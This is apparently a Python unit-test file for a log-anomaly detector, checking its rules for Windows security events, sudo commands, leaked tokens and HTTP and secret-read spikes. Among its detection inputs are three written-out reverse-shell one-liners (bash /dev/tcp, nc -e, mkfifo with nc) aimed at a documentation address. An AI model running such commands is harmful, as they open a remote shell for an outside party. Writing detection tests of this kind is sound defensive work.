"""Spec R, stage A2 (R2, R3): events are read through the families. Each kind of the key entities' events keeps its
family, the canonical field that names the key entity (its role) and its action; detections read canonical fields
(Windows event ids, Unix sudo and commands, OCSF findings), tokens and Authorization headers in clear are a leak, and
HTTP error bursts, response-size outliers and secret-read spikes are timeline findings. Invented events only
(documentation addresses, example names)."""
import json
import shutil
import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from test_drift import H, H0, write_case  # noqa: E402
from test_mapper_stream import stream_copy  # noqa: E402

from voyager.analyzers.anomalies import detect, rules, semantic  # noqa: E402

USER, IP = "jdoe", "203.0.113.7"


def win(eid, **kv):
    return f"EventCode={eid} " + " ".join(f"{k}={v}" for k, v in kv.items())


class WindowsRulesTest(unittest.TestCase):
    def ids(self, raw):
        return rules.scan(raw)[0]

    def test_each_event_id_is_found(self):
        cases = {"win.explicit": win(4648, SubjectUserName=USER, TargetUserName="admin", IpAddress=IP),
                 "win.privileges": win(4672, SubjectUserName=USER),
                 "win.account": win(4720, SubjectUserName=USER, TargetUserName="backup2"),
                 "win.group": win(4728, SubjectUserName=USER, TargetUserName="Domain Admins"),
                 "win.rc4": win(4769, TargetUserName=USER, ServiceName="svc_sql", TicketEncryptionType="0x17"),
                 "win.task": win(4698, SubjectUserName=USER, TaskName="\\Updater"),
                 "win.service": win(7045, ServiceName="updsvc", ImagePath="C:\\ProgramData\\u.exe")}
        for rid, raw in cases.items():
            with self.subTest(rid):
                self.assertIn(rid, self.ids(raw))
                self.assertTrue(rules.BY_ID[rid].criterion)

    def test_a_kerberos_ticket_with_aes_is_not_rc4(self):
        self.assertNotIn("win.rc4", self.ids(win(4769, TargetUserName=USER, TicketEncryptionType="0x12")))

    def test_a_web_server_starting_a_shell(self):
        raw = win(4688, SubjectUserName="IIS APPPOOL", NewProcessName="C:\\Windows\\System32\\cmd.exe",
                  ParentProcessName="C:\\Windows\\System32\\inetsrv\\w3wp.exe", CommandLine='"cmd.exe /c whoami"')
        self.assertIn("win.webshell", self.ids(raw))
        explorer = win(4688, NewProcessName="C:\\Windows\\System32\\cmd.exe",
                       ParentProcessName="C:\\Windows\\explorer.exe")
        self.assertNotIn("win.webshell", self.ids(explorer))

    def test_a_number_in_another_event_is_no_event_id(self):
        self.assertEqual([i for i in self.ids(f"GET /item/4720 HTTP/1.1 from {IP}") if i.startswith("win.")], [])


class UnixRulesTest(unittest.TestCase):
    def ids(self, raw):
        return rules.scan(raw)[0]

    def test_sudo(self):
        raw = f"Oct 20 10:00:00 web1 sudo[9]:     {USER} : TTY=pts/0 ; PWD=/home/{USER} ; USER=root ; COMMAND=/bin/bash"
        self.assertIn("unix.sudo", self.ids(raw))
        # sudo's working directory is no password, and a host's own command is no injection into a request
        self.assertNotIn("leak.secret", self.ids(raw))
        self.assertNotIn("web.cmd", self.ids(raw))

    def test_a_reverse_shell_on_its_own(self):
        for cmd in (f"bash -i >& /dev/tcp/{IP}/4444 0>&1", f"nc -e /bin/sh {IP} 4444",
                    f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {IP} 4444 >/tmp/f"):
            with self.subTest(cmd):
                raw = f"Oct 20 10:00:00 web1 sudo[9]: {USER} : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND={cmd}"
                self.assertIn("unix.revshell", self.ids(raw))
        self.assertNotIn("unix.revshell", self.ids("sudo[9]: jdoe : COMMAND=/usr/bin/nc -z 192.0.2.1 22"))

    def test_execution_from_a_temporary_folder(self):
        raw = f"Oct 20 10:00:00 web1 sudo[9]: {USER} : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/tmp/.x/kworker -d"
        self.assertIn("unix.tmpexec", self.ids(raw))
        clean = f"Oct 20 10:00:00 web1 sudo[9]: {USER} : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/ls /tmp"
        self.assertNotIn("unix.tmpexec", self.ids(clean))


class LeakAndFindingTest(unittest.TestCase):
    def test_authorization_and_tokens_in_clear(self):
        for raw in ("GET /api HTTP/1.1 Authorization: Bearer abcdefghijklmnop0123456789",
                    "Authorization: Basic ZXhhbXBsZTpleGFtcGxlcGFzcw==",
                    "token eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJqZG9lIn0.c2lnbmF0dXJlc2lnbmF0dXJl",
                    "push with ghp_abcdefghijklmnopqrstuvwxyz0123456789"):
            with self.subTest(raw):
                self.assertIn("leak.token", rules.scan(raw)[0])
        self.assertNotIn("leak.token", rules.scan("Authorization: Bearer ***")[0])

    def test_an_ocsf_finding_of_high_severity(self):
        ev = {"class_uid": 2004, "severity_id": 4, "finding_info": {"title": "Suspicious sign-in"},
              "operation": "detect", "level": "info"}
        self.assertIn("ocsf.finding", rules.scan(json.dumps(ev))[0])
        self.assertNotIn("ocsf.finding", rules.scan(json.dumps(dict(ev, severity_id=2)))[0])


class ReadTest(unittest.TestCase):
    def test_http_and_secret_reads(self):
        got = semantic.read(f'{IP} - {USER} [20/Oct/2026:10:00:00 +0000] "POST /login HTTP/1.1" 503 81234')
        self.assertEqual((got["status"], got["bytes"]), (5, 81234))
        vault = json.dumps({"time": "2026-10-20T10:00:00Z", "type": "request", "auth": {"display_name": USER},
                            "request": {"operation": "read", "path": "secret/data/db"}})
        self.assertTrue(semantic.read(vault)["secret"])
        self.assertFalse(semantic.read(vault.replace('"read"', '"list"'))["secret"])


def build(seeds, pulls, stage1=None):
    tmp = tempfile.mkdtemp()
    stage1 = stage1 or {slug: [(i, s, t - t % H, 1) for (i, s), evs in srcs.items() for t, _ in evs]
                        for slug, srcs in pulls.items()}
    write_case(Path(tmp) / "src", seeds, stage1, pulls)
    stream_copy(Path(tmp) / "src", Path(tmp) / "case")
    return tmp, Path(tmp) / "case"


class MapFamiliesTest(unittest.TestCase):
    """R2: the map keeps each kind's family, role and action; the report's kinds carry them."""

    @classmethod
    def setUpClass(cls):
        evs = [(H0 + h * H, win(4625, TargetUserName=USER, IpAddress=IP, LogonType=3)) for h in range(5)]
        evs += [(H0 + 6 * H, win(4648, SubjectUserName=USER, TargetUserName="admin", IpAddress=IP))]
        cls.tmp, cls.ed = build([(USER, "01_user")], {"01_user": {("win", "security"): evs}})

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def test_the_map_keeps_family_role_and_action(self):
        con = sqlite3.connect(self.ed / "mapper.db")
        try:
            rows = sorted(con.execute("SELECT fam, role, action FROM kind_fam").fetchall())
        finally:
            con.close()
        self.assertEqual(rows, [("windows", "subject account", "4648"), ("windows", "target account", "4625")])

    def test_the_report_kinds_carry_them(self):
        from voyager.analyzers.incident import window
        ks = window.kinds(self.ed, [("w", "win", "security", H0, H0 + 7 * H)])["w"]
        self.assertEqual(sorted((k["fam"], k["role"], k["action"]) for k in ks),
                         [("windows", "subject account", "4648"), ("windows", "target account", "4625")])

    def test_roles_come_from_the_fields(self):
        from voyager.analyzers.incident import story
        i = {"kinds": [{"sig": "EventCode=4625 TargetUserName=<key>", "n": 5, "fam": "windows",
                        "role": "target account"},
                       {"sig": "4648 <key> admin", "n": 1, "fam": "windows", "role": "subject account"}]}
        self.assertEqual(story.roles_text(i),
                         "the key entity is named as target account in 5 events, as subject account in 1 event")


class KindTest(unittest.TestCase):
    def test_a_windows_event_id_is_part_of_the_kind(self):
        from voyager import kinds
        a = kinds.template(win(4624, TargetUserName=USER, LogonType=3), [USER])
        b = kinds.template(win(4625, TargetUserName=USER, LogonType=3), [USER])
        self.assertNotEqual(a, b)
        self.assertIn("EventCode=4624", a)
        self.assertIn("LogonType=3", a)                 # what kind of logon it was is part of it too
        x = kinds.template('{"EventID": 4688, "pid": 4242}', [USER])
        self.assertEqual(x, '{"EventID": 4688, "pid": <n>}')


class FirstActionsTest(unittest.TestCase):
    """R1 (deferred to A2): a change lists the actions first seen with its key entity in it."""

    def test_a_new_source_names_its_first_actions(self):
        evs = [(H0 + 60 * H + 60 * m, win(4688 if m % 2 else 4672, SubjectUserName=USER,
                                         NewProcessName="C:\\Windows\\System32\\whoami.exe")) for m in range(8)]
        stage1 = {"01_user": [("web", "access", H0 + h * H, 5) for h in range(72)]
                  + [("win", "security", H0 + 60 * H, 8)]}
        pulls = {"01_user": {("web", "access"): [(H0 + h * H + 600, f"{USER} GET /index.html") for h in range(72)],
                             ("win", "security"): evs}}
        tmp, ed = build([(USER, "01_user")], pulls, stage1)
        try:
            f = next(f for f in detect.analyse(ed)["findings"] if f["cat"] == "new")
            self.assertEqual(sorted(a["action"] for a in f["first_actions"]), ["4672", "4688"])
            self.assertIn("first actions with it here: 4672, 4688", f["detail"])
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class HttpAndSecretTimelineTest(unittest.TestCase):
    def test_an_error_burst_and_a_secret_read_spike(self):
        ok = [(H0 + h * H + 60 * m, f'{IP} - {USER} [20/Oct/2026:10:00:00 +0000] "GET /a HTTP/1.1" 200 500') for h in range(48) for m in (1, 2)]
        bad = [(H0 + 30 * H + 20 * s, f'{IP} - {USER} [20/Oct/2026:10:00:00 +0000] "GET /admin/{s} HTTP/1.1" 404 120') for s in range(60)]
        reads = [(H0 + h * H + 60, json.dumps({"type": "request", "auth": {"display_name": USER},
                                               "request": {"operation": "read", "path": "secret/data/app"}}))
                 for h in range(48)]
        reads += [(H0 + 40 * H + 10 * s, json.dumps({"type": "request", "auth": {"display_name": USER},
                                                     "request": {"operation": "read", "path": f"secret/data/k{s}"}}))
                  for s in range(80)]
        tmp, ed = build([(USER, "01_user")], {"01_user": {("web", "access"): ok + bad, ("vault", "audit"): reads}})
        try:
            fs = detect.analyse(ed)["findings"]
            http = [(f["source"], f["t0"]) for f in fs if f["rule"] == "timeline.http"]
            self.assertEqual(http, [("web · access", H0 + 30 * H)])
            sec = [(f["source"], f["t0"]) for f in fs if f["rule"] == "timeline.secret"]
            self.assertEqual(sec, [("vault · audit", H0 + 40 * H)])
            self.assertTrue(all(f["criterion"] for f in fs if f["rule"] in ("timeline.http", "timeline.secret")))
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_a_response_size_outlier(self):
        ok = [(H0 + h * H + 60 * m, f'{IP} - {USER} [20/Oct/2026:10:00:00 +0000] "GET /a HTTP/1.1" 200 500') for h in range(48) for m in (1, 2)]
        big = [(H0 + 20 * H + 120, f'{IP} - {USER} [20/Oct/2026:10:00:00 +0000] "GET /export.zip HTTP/1.1" 200 734003200')]
        tmp, ed = build([(USER, "01_user")], {"01_user": {("web", "access"): ok + big}})
        try:
            got = [f for f in detect.analyse(ed)["findings"] if f["rule"] == "timeline.size"]
            self.assertEqual([(f["t0"], f["count"]) for f in got], [(H0 + 20 * H + 120, 1)])
            self.assertIn("734,003,200", got[0]["detail"])
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_missing_powershell_module_degrades_gracefully(self):
        from unittest import mock
        raw = win(4688, SubjectUserName=USER, NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                  CommandLine="powershell.exe -NoProfile -Command Get-Date")
        with mock.patch.object(semantic, "_ps", None):
            out = semantic.read(raw)
        self.assertEqual(out["rules"], [])


if __name__ == "__main__":
    unittest.main()
